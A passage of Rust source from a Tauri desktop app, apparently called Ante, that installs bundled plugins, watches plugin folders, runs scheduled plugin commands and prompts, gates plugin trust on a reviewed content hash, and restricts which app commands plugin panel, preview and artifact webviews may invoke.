            let _ = app.emit(CHANGED_EVENT, json!({ "cwd": null }));
        }
    });
}

/// The developer source omits the optional authoring resource.
pub(crate) fn install_authoring_skill(_ante_home: &Path) -> Result<bool, String> {
    // No bundled authoring resource in this source distribution.
    Ok(false)
}

// ---------------------------------------------------------------------------
// Bundled plugins (J-2a): `Resources/plugins/<id>/` → `<app data>/plugins/<id>/`

/// The bundled plugin's version file (compared to decide whether to update).
pub(crate) const BUNDLED_VERSION: &str = "version";
/// Written by the installer: marks a user-scope folder as app-bundled, so it
/// waits for the user's trust (see `PluginState::is_trusted`). Only a folder
/// with this marker is ever replaced by a bundled update.
pub(crate) const BUNDLED_MARKER: &str = ".ante-bundled";

#[derive(Debug, Clone, PartialEq, Eq)]
pub(crate) enum BundledOutcome {
    Installed,
    Updated,
    UpToDate,
    /// A folder with that id exists without the `.ante-bundled` marker: the
    /// user's (even if it has a `version` file), never replaced.
    KeptUserFolder,
}

/// Where the bundled plugins are: the installed app's resources; debug builds
/// run outside a bundle read the source checkout (like `markets.rs`).
fn bundled_plugins_source(app: &AppHandle) -> Option<PathBuf> {
    let resource = app.path().resource_dir().ok().map(|dir| dir.join("plugins"));
    let in_app_bundle = std::env::current_exe().ok().is_some_and(|exe| {
        exe.components().any(|c| c.as_os_str().to_string_lossy().ends_with(".app"))
    });
    if in_app_bundle {
        if let Some(dir) = resource.as_ref().filter(|d| d.is_dir()) {
            return Some(dir.clone());
        }
    }
    if cfg!(debug_assertions) {
        let repo = Path::new(env!("CARGO_MANIFEST_DIR")).join("resources").join("plugins");
        if repo.is_dir() {
            return Some(repo);
        }
    }
    resource.filter(|d| d.is_dir())
}

fn read_version(dir: &Path) -> Option<String> {
    std::fs::read_to_string(dir.join(BUNDLED_VERSION))
        .ok()
        .map(|v| v.trim().to_string())
        .filter(|v| !v.is_empty())
}

/// Copies regular files and folders (symlinks and `.DS_Store` skipped),
/// keeping the executable bit.
fn copy_tree(from: &Path, to: &Path, budget: &mut usize) -> Result<(), String> {
    std::fs::create_dir_all(to).map_err(|e| format!("{}: {e}", to.display()))?;
    for entry in std::fs::read_dir(from).map_err(|e| format!("{}: {e}", from.display()))?.flatten() {
        let name = entry.file_name();
        if name == ".DS_Store" {
            continue;
        }
        *budget = budget.checked_sub(1).ok_or("Bundled plugin has too many files")?;
        let source = entry.path();
        let meta = std::fs::symlink_metadata(&source).map_err(|e| e.to_string())?;
        if meta.is_dir() {
            copy_tree(&source, &to.join(&name), budget)?;
        } else if meta.is_file() {
            std::fs::copy(&source, to.join(&name)).map_err(|e| format!("{}: {e}", source.display()))?;
        }
    }
    Ok(())
}

/// App bundlers do not always keep the executable bit on resources: every
/// `commands[].run` / `services[].run` of the copied manifest (inside the
/// folder) is made executable.
fn mark_runs_executable(dir: &Path) {
    #[cfg(unix)]
    {
        use std::os::unix::fs::PermissionsExt;
        let Ok(raw) = std::fs::read(dir.join(MANIFEST)) else { return };
        let Ok(value) = serde_json::from_slice::<Value>(&raw) else { return };
        let runs = ["commands", "services"].into_iter().flat_map(|key| {
            value.get(key).and_then(Value::as_array).cloned().unwrap_or_default()
        });
        for entry in runs {
            let Some(run) = entry.get("run").and_then(Value::as_str) else { continue };
            if let Ok(path) = resolve_inside(dir, run) {
                let _ = std::fs::set_permissions(&path, std::fs::Permissions::from_mode(0o755));
            }
        }
    }
    #[cfg(not(unix))]
    let _ = dir;
}

/// Installs or updates one bundled plugin folder `src` into `user_root`.
/// Replaces only a folder the installer wrote (it has `.ante-bundled`); any
/// other folder with that id is the user's and is kept. Keeps state.json (so a
/// disabled plugin stays disabled; a changed one needs trust again).
pub(crate) fn install_bundled_plugin(src: &Path, user_root: &Path) -> Result<BundledOutcome, String> {
    let id = src
        .file_name()
        .and_then(|n| n.to_str())
        .filter(|id| valid_id(id) && !RESERVED_IDS.contains(id))
        .ok_or_else(|| format!("{}: not a plugin id", src.display()))?
        .to_string();
    let version = read_version(src).ok_or_else(|| format!("{id}: bundled plugin has no {BUNDLED_VERSION} file"))?;
    let dest = user_root.join(&id);
    let existed = dest.exists();
    if existed {
        // symlink_metadata: a marker that is a symlink does not count.
        let ours = std::fs::symlink_metadata(&dest).is_ok_and(|m| m.is_dir())
            && std::fs::symlink_metadata(dest.join(BUNDLED_MARKER)).is_ok_and(|m| m.is_file());
        if !ours {
            return Ok(BundledOutcome::KeptUserFolder);
        }
        if read_version(&dest).as_deref() == Some(version.as_str()) {
            return Ok(BundledOutcome::UpToDate);
        }
    }
    std::fs::create_dir_all(user_root).map_err(|e| e.to_string())?;
    let nonce = uuid::Uuid::new_v4().simple().to_string();
    let staging = user_root.join(format!(".{id}.install-{nonce}"));
    let result = (|| {
        let mut budget = TRUST_MAX_FILES;
        copy_tree(src, &staging, &mut budget)?;
        mark_runs_executable(&staging);
        std::fs::write(staging.join(BUNDLED_MARKER), format!("{version}\n")).map_err(|e| e.to_string())?;
        if existed {
            let old = user_root.join(format!(".{id}.old-{nonce}"));
            std::fs::rename(&dest, &old).map_err(|e| e.to_string())?;
            if let Err(error) = std::fs::rename(&staging, &dest) {
                let _ = std::fs::rename(&old, &dest);
                return Err(error.to_string());
            }
            // Only the app's own previous copy (it had the bundled marker).
            let _ = std::fs::remove_dir_all(&old);
        } else {
            std::fs::rename(&staging, &dest).map_err(|e| e.to_string())?;
        }
        Ok(())
    })();
    if let Err(error) = result {
        let _ = std::fs::remove_dir_all(&staging);
        return Err(error);
    }
    Ok(if existed { BundledOutcome::Updated } else { BundledOutcome::Installed })
}

/// Every bundled plugin under `src_root` (folders holding a manifest).
pub(crate) fn install_bundled_from(src_root: &Path, user_root: &Path) -> Vec<(String, Result<BundledOutcome, String>)> {
    let Ok(entries) = std::fs::read_dir(src_root) else { return Vec::new() };
    let mut dirs: Vec<PathBuf> = entries
        .flatten()
        .map(|e| e.path())
        .filter(|p| p.is_dir() && p.join(MANIFEST).is_file())
        .collect();
    dirs.sort();
    dirs.iter()
        .map(|dir| {
            let id = dir.file_name().map(|n| n.to_string_lossy().into_owned()).unwrap_or_default();
            (id, install_bundled_plugin(dir, user_root))
        })
        .collect()
}

/// At launch: installs or updates the app's bundled plugins in the user's
/// plugin folder. They still wait for the user's trust before running.
pub fn install_bundled_plugins(app: &AppHandle) {
    let (Some(source), Ok(paths)) = (bundled_plugins_source(app), paths(app)) else { return };
    // Before anything is evaluated for trust: the app's own copy is the reference.
    register_bundled_references(&source);
    for (id, outcome) in install_bundled_from(&source, &paths.user_root) {
        let note = match outcome {
            Ok(BundledOutcome::Installed) => "bundled plugin installed",
            Ok(BundledOutcome::Updated) => "bundled plugin updated (trust it again)",
            Ok(_) => continue,
            Err(error) => {
                append_log(&paths.log_dir, &id, &format!(
                    "[{}] bundled plugin not installed: {error}\n",
                    utc_stamp(crate::session_store::now_millis())
                ));
                continue;
            }
        };
        append_log(&paths.log_dir, &id, &format!("[{}] {note}\n", utc_stamp(crate::session_store::now_millis())));
    }
}

// ---------------------------------------------------------------------------
// Service (Tauri state)

#[derive(Clone, Debug)]
struct PanelEntry {
    plugin_id: String,
    panel_id: String,
    title: String,
    plugin_dir: PathBuf,
    entry: String,
    project_root: Option<PathBuf>,
    session_id: Option<String>,
    host: String,
    connect: Vec<String>,
}

#[derive(Debug, Clone, Serialize)]
#[serde(rename_all = "camelCase")]
pub struct ScheduledPrompt {
    pub plugin_id: String,
    pub cwd: Option<String>,
    pub prompt: String,
}

#[derive(Default)]
pub struct PluginService {
    /// Serializes state.json read-modify-write.
    state_lock: Mutex<()>,
    watched: Mutex<BTreeSet<PathBuf>>,
    prompts: Mutex<Vec<ScheduledPrompt>>,
    /// Panel webview label → what it serves.
    panels: Mutex<HashMap<String, PanelEntry>>,
    /// Window label → the label of its current panel webview.
    current_panel: Mutex<HashMap<String, String>>,
    /// Why plugin MCP servers could not be synced (shown in Settings).
    mcp_notice: Mutex<Option<String>>,
}

/// Makes every panel webview label unique, so a webview is never reused for
/// another plugin (its page could otherwise act under the new identity).
static PANEL_NONCE: std::sync::atomic::AtomicU64 = std::sync::atomic::AtomicU64::new(1);

pub(crate) fn paths(app: &AppHandle) -> Result<Paths, String> {
    let dir = app.path().app_data_dir().map_err(|e| e.to_string())?;
    Ok(Paths::under(&dir))
}

pub(crate) fn project_of(cwd: Option<&str>) -> Option<PathBuf> {
    let cwd = cwd.filter(|c| !c.trim().is_empty())?;
    let path = crate::fs::expand_home(cwd);
    Some(std::fs::canonicalize(&path).unwrap_or(path))
}

/// Watches `project`'s plugin folder for changes (bounded).
pub(crate) fn watch_project(app: &AppHandle, project: Option<&Path>) {
    watch(app, project);
}

fn watch(app: &AppHandle, project: Option<&Path>) {
    let Some(project) = project else { return };
    if let Some(service) = app.try_state::<PluginService>() {
        let mut watched = service.watched.lock().unwrap();
        if watched.len() < MAX_WATCHED || watched.contains(project) {
            watched.insert(project.to_path_buf());
        }
    }
}

pub(crate) fn update_state<T>(
    app: &AppHandle,
    change: impl FnOnce(&mut PluginState) -> Result<T, String>,
) -> Result<T, String> {
    let paths = paths(app)?;
    let service = app.state::<PluginService>();
    let _guard = service.state_lock.lock().unwrap();
    let mut state = PluginState::load(&paths.state_file);
    let out = change(&mut state)?;
    state.save(&paths.state_file)?;
    Ok(out)
}

fn list_infos(app: &AppHandle, project: Option<&Path>) -> Result<Vec<PluginInfo>, String> {
    let paths = paths(app)?;
    let state = PluginState::load(&paths.state_file);
    Ok(discover(project, &paths.user_root)
        .iter()
        .map(|p| info(p, &state))
        .collect())
}

fn find(app: &AppHandle, project: Option<&Path>, id: &str) -> Result<Plugin, String> {
    let paths = paths(app)?;
    discover(project, &paths.user_root)
        .into_iter()
        .find(|p| p.id == id && !p.shadowed)
        .ok_or_else(|| format!("No plugin \"{id}\""))
}

pub(crate) fn init(app: &AppHandle) {
    app.manage(PluginService::default());
    if let Ok(paths) = paths(app) {
        plugin_services::init(app, &service_pid_dir(&paths));
    }
    // Dev builds never touch the user's real Ante settings on their own.
    if !cfg!(debug_assertions) {
        sync_mcp_servers(app);
    }
    let app = app.clone();
    std::thread::spawn(move || {
        let mut last: HashMap<Option<PathBuf>, u64> = HashMap::new();
        loop {
            std::thread::sleep(WATCH_INTERVAL);
            watch_tick(&app, &mut last);
        }
    });
}

/// Fingerprint (mtime + size of every file, bounded walk) of one plugins root.
fn fingerprint(root: &Path) -> u64 {
    use std::hash::{Hash, Hasher};
    let mut hasher = std::collections::hash_map::DefaultHasher::new();
    let mut stack = vec![(root.to_path_buf(), 0usize)];
    let mut seen = 0usize;
    while let Some((dir, depth)) = stack.pop() {
        let Ok(entries) = std::fs::read_dir(&dir) else { continue };
        let mut entries: Vec<_> = entries.flatten().collect();
        entries.sort_by_key(|e| e.file_name());
        for entry in entries {
            seen += 1;
            if seen > 2000 {
                return hasher.finish();
            }
            let path = entry.path();
            if path.file_name().is_some_and(|n| n == "logs" || n == "state.json") && depth == 0 {
                continue;
            }
            path.hash(&mut hasher);
            if let Ok(meta) = std::fs::metadata(&path) {
                meta.len().hash(&mut hasher);
                if let Ok(modified) = meta.modified() {
                    modified.hash(&mut hasher);
                }
                if meta.is_dir() && depth < 5 {
                    stack.push((path, depth + 1));
                }
            }
        }
    }
    hasher.finish()
}

fn watch_tick(app: &AppHandle, last: &mut HashMap<Option<PathBuf>, u64>) {
    let Ok(paths) = paths(app) else { return };
    let service = app.state::<PluginService>();
    let watched: Vec<PathBuf> = service.watched.lock().unwrap().iter().cloned().collect();
    let mut roots: Vec<(Option<PathBuf>, PathBuf)> = vec![(None, paths.user_root.clone())];
    roots.extend(watched.into_iter().map(|p| (Some(p.clone()), project_plugins_dir(&p))));
    for (project, root) in roots {
        let print = fingerprint(&root);
        let previous = last.insert(project.clone(), print);
        if previous.is_some_and(|p| p != print) {
            let _ = app.emit(
                CHANGED_EVENT,
                json!({ "cwd": project.as_deref().map(path_key) }),
            );
            reload_panels_under(app, &root);
            sync_mcp_servers(app);
            sync_services(app);
        }
    }
}

fn reload_panels_under(app: &AppHandle, root: &Path) {
    let canonical = std::fs::canonicalize(root).unwrap_or_else(|_| root.to_path_buf());
    let labels: Vec<String> = app
        .state::<PluginService>()
        .panels
        .lock()
        .unwrap()
        .iter()
        .filter(|(_, e)| e.plugin_dir.starts_with(&canonical))
        .map(|(label, _)| label.clone())
        .collect();
    for label in labels {
        if let Some(webview) = app.get_webview(&label) {
            let _ = webview.reload();
        }
    }
}

/// Fires `subscribe('refresh')` in every open panel served from under `root`
/// (the explicit "reload plugins" path; file edits hard-reload instead).
fn refresh_panels_under(app: &AppHandle, root: &Path) {
    let canonical = std::fs::canonicalize(root).unwrap_or_else(|_| root.to_path_buf());
    let labels: Vec<String> = app
        .state::<PluginService>()
        .panels
        .lock()
        .unwrap()
        .iter()
        .filter(|(_, e)| e.plugin_dir.starts_with(&canonical))
        .map(|(label, _)| label.clone())
        .collect();
    for label in labels {
        if let Some(webview) = app.get_webview(&label) {
            let _ = webview.eval(PANEL_REFRESH_JS);
        }
    }
}

const PANEL_REFRESH_JS: &str = "window.__antePanelEmit && window.__antePanelEmit('refresh')";

/// Called from the background scheduler tick (only while this process owns
/// the schedule lock).
pub(crate) fn schedule_tick(app: &AppHandle, now: i64) {
    let Ok(app_data) = app.path().app_data_dir() else { return };
    let paths = Paths::under(&app_data);
    let Some(service) = app.try_state::<PluginService>() else { return };
    // Discovery (which hashes plugin folders) runs outside the state lock;
    // only the claim below is a read-modify-write of state.json.
    let mut plugins = discover(None, &paths.user_root);
    let projects: Vec<PathBuf> =
        PluginState::load(&paths.state_file).trust.keys().map(PathBuf::from).collect();
    for project in projects {
        plugins.extend(scan_root(&project_plugins_dir(&project), Scope::Project, Some(&project)));
    }
    let due = {
        let _guard = service.state_lock.lock().unwrap();
        let mut state = PluginState::load(&paths.state_file);
        let due = claim_due(&plugins, &mut state, now);
        if !due.is_empty() {
            let _ = state.save(&paths.state_file);
        }
        due
    };
    let mut prompts = false;
    for item in due {
        match item {
            Due::Command { project, id, command, input } => {
                let paths = Paths::under(&app_data);
                std::thread::spawn(move || {
                    let _ = run_plugin_command(
                        &paths,
                        project.as_deref(),
                        &id,
                        &command,
                        &input,
                        "schedule",
                        Some(crate::harness::gui_search_path()),
                    );
                });
            }
            Due::Prompt { project, id, prompt } => {
                append_log(&paths.log_dir, &id, &format!(
                    "[{}] schedule prompt queued\n",
                    utc_stamp(now)
                ));
                service.prompts.lock().unwrap().push(ScheduledPrompt {
                    plugin_id: id,
                    cwd: project.as_deref().map(path_key),
                    prompt,
                });
                prompts = true;
            }
        }
    }
    if prompts {
        crate::background_schedule::wake_webview(app);
        let _ = app.emit(PROMPT_EVENT, ());
    }
}

// ---------------------------------------------------------------------------
// Commands

#[derive(Debug, Clone, Serialize)]
#[serde(rename_all = "camelCase")]
pub struct PluginListing {
    pub plugins: Vec<PluginInfo>,
    pub user_dir: String,
    pub project_dir: Option<String>,
    /// Why plugin MCP servers could not be registered (e.g. a commented
    /// settings.json), with the entries to add by hand.
    pub mcp_notice: Option<String>,
}

fn listing(app: &AppHandle, project: Option<&Path>) -> Result<PluginListing, String> {
    let paths = paths(app)?;
    let state = PluginState::load(&paths.state_file);
    let undecided = discover(project, &paths.user_root).iter().any(|plugin| state.is_undecided(plugin));
    Ok(PluginListing {
        plugins: list_infos(app, project)?,
        user_dir: path_key(&paths.user_root),
        project_dir: project.map(|p| path_key(&project_plugins_dir(p))),
        mcp_notice: if undecided {
            Some("The file with your plugin choices could not be read, so plugins are off until you turn them on. The old file is kept as state.damaged.json in the plugins folder.".into())
        } else {
            app.state::<PluginService>().mcp_notice.lock().unwrap().clone()
        },
    })
}

#[tauri::command]
pub async fn plugins_list(app: AppHandle, cwd: Option<String>) -> Result<PluginListing, String> {
    let project = project_of(cwd.as_deref());
    watch(&app, project.as_deref());
    tauri::async_runtime::spawn_blocking(move || listing(&app, project.as_deref()))
        .await
        .map_err(|e| e.to_string())?
}

/// Active plugins the caller may use: the user's plus those of the caller's
/// own project (`cwd`). Other projects' plugins never appear (a project
/// plugin shadows a same-id user plugin, as everywhere else).
#[tauri::command]
pub async fn plugins_catalog(app: AppHandle, cwd: Option<String>) -> Result<Vec<PluginInfo>, String> {
    let project = project_of(cwd.as_deref());
    tauri::async_runtime::spawn_blocking(move || {
        let paths = paths(&app)?;
        let state = PluginState::load(&paths.state_file);
        Ok(discover(project.as_deref(), &paths.user_root)
            .iter()
            .filter(|p| state.is_active(p))
            .map(|p| info(p, &state))
            .collect())
    })
    .await
    .map_err(|e| e.to_string())?
}

// ---------------------------------------------------------------------------
// Menu bar items (H-3)

#[derive(Debug, Clone, PartialEq)]
pub(crate) enum MenuAction {
    Command(String),
    Panel { id: String, title: String },
    Prompt(String),
}

/// One `menuBar[]` item of an active plugin, with what is needed to act on it.
#[derive(Debug, Clone)]
pub(crate) struct MenuContribution {
    pub item: crate::menubar::PluginMenuItem,
    pub plugin_id: String,
    pub project_root: Option<PathBuf>,
    pub action: MenuAction,
    pub value_command: Option<String>,
}

/// Items of plugins that are valid, trusted and enabled; the id is namespaced
/// `plugin:<plugin id>:<item id>`.
pub(crate) fn contributions_from(plugins: &[Plugin], state: &PluginState) -> Vec<MenuContribution> {
    let mut out = Vec::new();
    for plugin in plugins.iter().filter(|p| state.is_active(p)) {
        let Ok(loaded) = &plugin.loaded else { continue };
        for spec in &loaded.manifest.menu_bar {
            let action = match (&spec.action.command, &spec.action.panel, &spec.action.prompt) {
                (Some(command), None, None) => MenuAction::Command(command.clone()),
                (None, Some(panel), None) => MenuAction::Panel {
                    id: panel.clone(),
                    title: loaded
                        .manifest
                        .panels
                        .iter()
                        .find(|p| &p.id == panel)
                        .map(|p| p.title.clone())
                        .unwrap_or_else(|| panel.clone()),
                },
                (None, None, Some(prompt)) => MenuAction::Prompt(prompt.clone()),
                _ => continue,
            };
            out.push(MenuContribution {
                item: crate::menubar::PluginMenuItem {
                    item_id: crate::menubar::plugin_item_id(&plugin.id, &spec.id),
                    title: spec.title.clone(),
                    has_value: spec.value.is_some(),
                    interval_sec: spec.value.as_ref().map_or(0, |v| v.interval_sec),
                },
                plugin_id: plugin.id.clone(),
                project_root: plugin.project_root.clone(),
                action,
                value_command: spec.value.as_ref().map(|v| v.command.clone()),
            });
        }
    }
    out
}

/// Active plugins of every project the app knows plus user plugins (the same
/// set the action catalog lists).
pub(crate) fn menu_contributions(app: &AppHandle) -> Vec<MenuContribution> {
    let Ok(paths) = paths(app) else { return Vec::new() };
    let state = PluginState::load(&paths.state_file);
    let mut projects: BTreeSet<PathBuf> = state.trust.keys().map(PathBuf::from).collect();
    if let Some(service) = app.try_state::<PluginService>() {
        projects.extend(service.watched.lock().unwrap().iter().cloned());
    }
    let mut plugins = discover(None, &paths.user_root);
    for project in projects {
        plugins.extend(scan_root(&project_plugins_dir(&project), Scope::Project, Some(&project)));
    }
    contributions_from(&plugins, &state)
}

/// Runs a contribution's command (`value` or `action`) with an empty input.
pub(crate) fn run_menu_command(
    app: &AppHandle,
    contribution: &MenuContribution,
    command: &str,
) -> Result<Value, String> {
    let paths = paths(app)?;
    run_plugin_command(
        &paths,
        contribution.project_root.as_deref(),
        &contribution.plugin_id,
        command,
        &json!({}),
        "menubar",
        Some(crate::harness::gui_search_path()),
    )
}

/// Queues a prompt session exactly like a `prompt` schedule does.
pub(crate) fn queue_menu_prompt(app: &AppHandle, contribution: &MenuContribution, prompt: &str) {
    let Some(service) = app.try_state::<PluginService>() else { return };
    service.prompts.lock().unwrap().push(ScheduledPrompt {
        plugin_id: contribution.plugin_id.clone(),
        cwd: contribution.project_root.as_deref().map(path_key),
        prompt: prompt.to_string(),
    });
    crate::background_schedule::wake_webview(app);
    let _ = app.emit(PROMPT_EVENT, ());
}

#[tauri::command]
pub async fn plugins_run(
    app: AppHandle,
    cwd: Option<String>,
    id: String,
    command: String,
    input: Option<Value>,
) -> Result<Value, String> {
    let project = project_of(cwd.as_deref());
    watch(&app, project.as_deref());
    let paths = paths(&app)?;
    tauri::async_runtime::spawn_blocking(move || {
        run_plugin_command(
            &paths,
            project.as_deref(),
            &id,
            &command,
            &input.unwrap_or_else(|| json!({})),
            "call",
            Some(crate::harness::gui_search_path()),
        )
    })
    .await
    .map_err(|e| e.to_string())?
}

/// Trust (or revoke) a project plugin. Only the Settings UI calls this; it is
/// not a catalog action, so agents cannot trust plugins. Trusting needs the
/// `hash` the dialog showed: if the folder changed since, it is refused.
#[tauri::command]
pub async fn plugins_trust(
    app: AppHandle,
    cwd: Option<String>,
    id: String,
    trusted: bool,
    hash: Option<String>,
) -> Result<PluginListing, String> {
    let project = project_of(cwd.as_deref());
    tauri::async_runtime::spawn_blocking(move || {
        let plugin = find(&app, project.as_deref(), &id)?;
        if plugin.scope == Scope::User && !plugin.bundled {
            return Err("Only project and bundled plugins need trust".into());
        }
        if plugin.builtin {
            // The app's own unmodified copy is trusted by the app: nothing to
            // grant, and a "revoke" would only be undone by the next load.
            return if trusted {
                listing(&app, project.as_deref())
            } else {
                Err("Built-in plugins are trusted by the app. Disable the plugin instead.".into())
            };
        }
        let bundled = plugin.scope == Scope::User;
        let project_key = match (&project, bundled) {
            (_, true) => None,
            (Some(project), false) => Some(path_key(project)),
            (None, false) => return Err("A project is required".into()),
        };
        let current = match &plugin.loaded {
            Ok(loaded) => loaded.hash.clone(),
            Err(error) if trusted => return Err(format!("Fix the manifest first: {error}")),
            Err(_) => String::new(),
        };
        if trusted {
            check_reviewed_hash(&current, hash.as_deref())?;
        }
        let hash = current;
        update_state(&app, |state| {
            if trusted {
                state.shown.insert(hash.clone());
            }
            let Some(key) = &project_key else {
                if trusted {
                    state.bundled_trust.insert(id.clone(), hash);
                } else {
                    state.bundled_trust.remove(&id);
                }
                return Ok(());
            };
            let entry = state.trust.entry(key.clone()).or_default();
            if trusted {
                entry.insert(id.clone(), hash);
            } else {
                entry.remove(&id);
            }
            if entry.is_empty() {
                state.trust.remove(key);
            }
            Ok(())
        })?;
        sync_mcp_servers(&app);
        sync_services(&app);
        // One that is open said that the plugin was not trusted.
        reload_panels_under(&app, &plugin.dir);
        let _ = app.emit(CHANGED_EVENT, json!({ "cwd": project.as_deref().map(path_key) }));
        listing(&app, project.as_deref())
    })
    .await
    .map_err(|e| e.to_string())?
}

/// The hash the user reviewed must still be the plugin's hash on disk.
pub(crate) fn check_reviewed_hash(current: &str, reviewed: Option<&str>) -> Result<(), String> {
    match reviewed {
        Some(reviewed) if reviewed == current => Ok(()),
        Some(_) => Err(TRUST_CHANGED_ERROR.into()),
        None => Err("Trusting a plugin needs the hash that was reviewed".into()),
    }
}

/// The Settings dialog matches this prefix to refresh and ask again.
pub(crate) const TRUST_CHANGED_ERROR: &str =
    "This plugin changed after you reviewed it. Review it again before trusting it.";

#[tauri::command]
pub async fn plugins_set_enabled(
    app: AppHandle,
    cwd: Option<String>,
    id: String,
    enabled: bool,
) -> Result<PluginListing, String> {
    let project = project_of(cwd.as_deref());
    tauri::async_runtime::spawn_blocking(move || {
        let plugin = find(&app, project.as_deref(), &id)?;
        update_state(&app, |state| {
            state.set_enabled(&plugin, enabled);
            Ok(())
        })?;
        sync_mcp_servers(&app);
        sync_services(&app);
        let _ = app.emit(CHANGED_EVENT, json!({ "cwd": project.as_deref().map(path_key) }));
        listing(&app, project.as_deref())
    })
    .await
    .map_err(|e| e.to_string())?
}

#[tauri::command]
pub async fn plugins_reload(app: AppHandle, cwd: Option<String>) -> Result<PluginListing, String> {
    let project = project_of(cwd.as_deref());
    watch(&app, project.as_deref());
    tauri::async_runtime::spawn_blocking(move || {
        let paths = paths(&app)?;
        refresh_panels_under(&app, &paths.user_root);
        if let Some(project) = &project {
            refresh_panels_under(&app, &project_plugins_dir(project));
        }
        sync_mcp_servers(&app);
        sync_services(&app);
        let _ = app.emit(CHANGED_EVENT, json!({ "cwd": project.as_deref().map(path_key) }));
        listing(&app, project.as_deref())
    })
    .await
    .map_err(|e| e.to_string())?
}

#[tauri::command]
pub async fn plugins_new(
    app: AppHandle,
    cwd: Option<String>,
    id: String,
    scope: Option<String>,
    template: Option<String>,
) -> Result<PluginInfo, String> {
    let project = project_of(cwd.as_deref());
    watch(&app, project.as_deref());
    tauri::async_runtime::spawn_blocking(move || {
        let paths = paths(&app)?;
        let scope = scope.as_deref().unwrap_or("user");
        let root = match scope {
            "user" => paths.user_root.clone(),
            "project" => project_plugins_dir(project.as_deref().ok_or("scope \"project\" needs a project")?),
            _ => return Err("scope must be \"project\" or \"user\"".into()),
        };
        if scope == "user" && project.as_deref().is_some_and(|p| project_plugins_dir(p).join(&id).exists()) {
            return Err(format!("This project already has a plugin \"{id}\""));
        }
        scaffold(&root, &id, template.as_deref().unwrap_or("command"))?;
        let _ = app.emit(CHANGED_EVENT, json!({ "cwd": project.as_deref().map(path_key) }));
        let plugin = find(&app, project.as_deref(), &id)?;
        let state = PluginState::load(&paths.state_file);
        Ok(info(&plugin, &state))
    })
    .await
    .map_err(|e| e.to_string())?
}

#[tauri::command]
pub async fn plugins_logs(app: AppHandle, id: String, max_bytes: Option<usize>) -> Result<String, String> {
    if !valid_id(&id) {
        return Err("Invalid plugin id".into());
    }
    let paths = paths(&app)?;
    Ok(read_log(&paths.log_dir, &id, max_bytes.unwrap_or(64 * 1024).clamp(1, 1024 * 1024)))
}

/// Where a plugin's log lives (the panel's "Open logs" opens it).
#[tauri::command]
pub async fn plugins_log_path(app: AppHandle, id: String) -> Result<String, String> {
    if !valid_id(&id) {
        return Err("Invalid plugin id".into());
    }
    let paths = paths(&app)?;
    let path = log_path(&paths.log_dir, &id);
    if !path.exists() {
        // Open something rather than nothing: an empty log says "no output yet".
        append_log(&paths.log_dir, &id, "");
        if !path.exists() {
            let _ = std::fs::write(&path, b"");
        }
    }
    Ok(path.to_string_lossy().into_owned())
}

#[tauri::command]
pub fn plugins_take_scheduled_prompts(service: State<'_, PluginService>) -> Vec<ScheduledPrompt> {
    std::mem::take(&mut *service.prompts.lock().unwrap())
}

// ---------------------------------------------------------------------------
// Panels (G-7)

const BRIDGE_SCRIPT: &str = r#"
(function () {
  if (window.ante) return;
  var internals = window.__TAURI_INTERNALS__;
  var invoke = internals && internals.invoke ? internals.invoke.bind(internals) : null;
  var subs = { refresh: [] };
  function call(command, input) {
    if (!invoke) return Promise.reject(new Error('Bridge unavailable'));
    return invoke('plugin_panel_call', { command: String(command), input: input === undefined ? {} : input });
  }
  function context() {
    if (!invoke) return Promise.reject(new Error('Bridge unavailable'));
    return invoke('plugin_panel_context', {});
  }
  function subscribe(event, fn) {
    if (!subs[event]) throw new Error('Unknown event: ' + event);
    subs[event].push(fn);
    return function () { subs[event] = subs[event].filter(function (f) { return f !== fn; }); };
  }
  var api = Object.freeze({ call: call, context: context, subscribe: subscribe });
  Object.defineProperty(window, 'ante', { value: api });
  Object.defineProperty(window, '__antePanelEmit', {
    value: function (event) {
      (subs[event] || []).forEach(function (fn) { try { fn(); } catch (e) { console.error(e); } });
      window.postMessage({ type: 'ante:' + event }, '*');
    }
  });
  // postMessage form of call: {type:'ante:call', id, command, input} → {type:'ante:result', id, ok, result|error}.
  window.addEventListener('message', function (e) {
    var d = e.data;
    if (e.source !== window || !d || d.type !== 'ante:call') return;
    call(d.command, d.input).then(
      function (result) { window.postMessage({ type: 'ante:result', id: d.id, ok: true, result: result }, '*'); },
      function (error) { window.postMessage({ type: 'ante:result', id: d.id, ok: false, error: String(error) }, '*'); }
    );
  });
})();
"#;

/// Label prefix of the preview pane's child webviews (external pages).
pub(crate) const PREVIEW_PREFIX: &str = "preview-";

/// Wraps the app's invoke handler (see [`invoke_allowed`]): `plugin-panel-*`
/// webviews reach only the panel bridge commands, `preview-*` webviews
/// (external pages in the preview pane) and `anteartifact:` pages reach none.
/// (Plugin-namespaced commands such as `plugin:event|*` are already denied by
/// the ACL for the child webviews: no capability names those labels.)
pub(crate) fn guard_invoke<R: Runtime, F>(inner: F) -> impl Fn(Invoke<R>) -> bool + Send + Sync + 'static
where
    F: Fn(Invoke<R>) -> bool + Send + Sync + 'static,
{
    move |invoke: Invoke<R>| {
        let origin = invoke
            .message
            .headers()
            .get("Origin")
            .and_then(|v| v.to_str().ok())
            .map(str::to_string);
        if !invoke_allowed(
            invoke.message.webview_ref().label(),
            origin.as_deref(),
            invoke.message.command(),
        ) {
            let command = invoke.message.command().to_string();
            invoke
                .resolver
                .reject(format!("{command} is not available to this page"));
            return true;
        }
        inner(invoke)
    }
}

/// HTML artifacts are served by `anteartifact:` into `sandbox="allow-scripts"`
/// frames of the main webview. They talk to the app only through postMessage
/// and need no command. Tauri already withholds the invoke key from sub-frames
/// and rejects the opaque `null` origin, so this is defence in depth: an
/// invoke whose Origin is an artifact page (or opaque) is refused outright.
fn artifact_origin(origin: &str) -> bool {
    let origin = origin.trim().to_ascii_lowercase();
    origin == "null"
        || origin.starts_with(&format!("{}:", crate::artifacts::HTML_SCHEME))
        || origin.starts_with(&format!("http://{}.localhost", crate::artifacts::HTML_SCHEME))
        || origin.starts_with(&format!("https://{}.localhost", crate::artifacts::HTML_SCHEME))
}

/// The allow/deny table for app commands, by webview label and request Origin.
pub(crate) fn invoke_allowed(label: &str, origin: Option<&str>, command: &str) -> bool {
    if label.starts_with(PREVIEW_PREFIX) {
        return false;
    }
    if origin.is_some_and(artifact_origin) {
        return false;
    }
    panel_invoke_allowed(label, command)
}

pub(crate) fn panel_invoke_allowed(label: &str, command: &str) -> bool {
    !label.starts_with(PANEL_PREFIX) || PANEL_COMMANDS.contains(&command)
}

/// The window's current panel webview label (`plugin-panel-<window>-<n>`).
fn panel_label(window: &Window) -> String {
    window
        .app_handle()
        .try_state::<PluginService>()
        .and_then(|s| s.current_panel.lock().unwrap().get(window.label()).cloned())
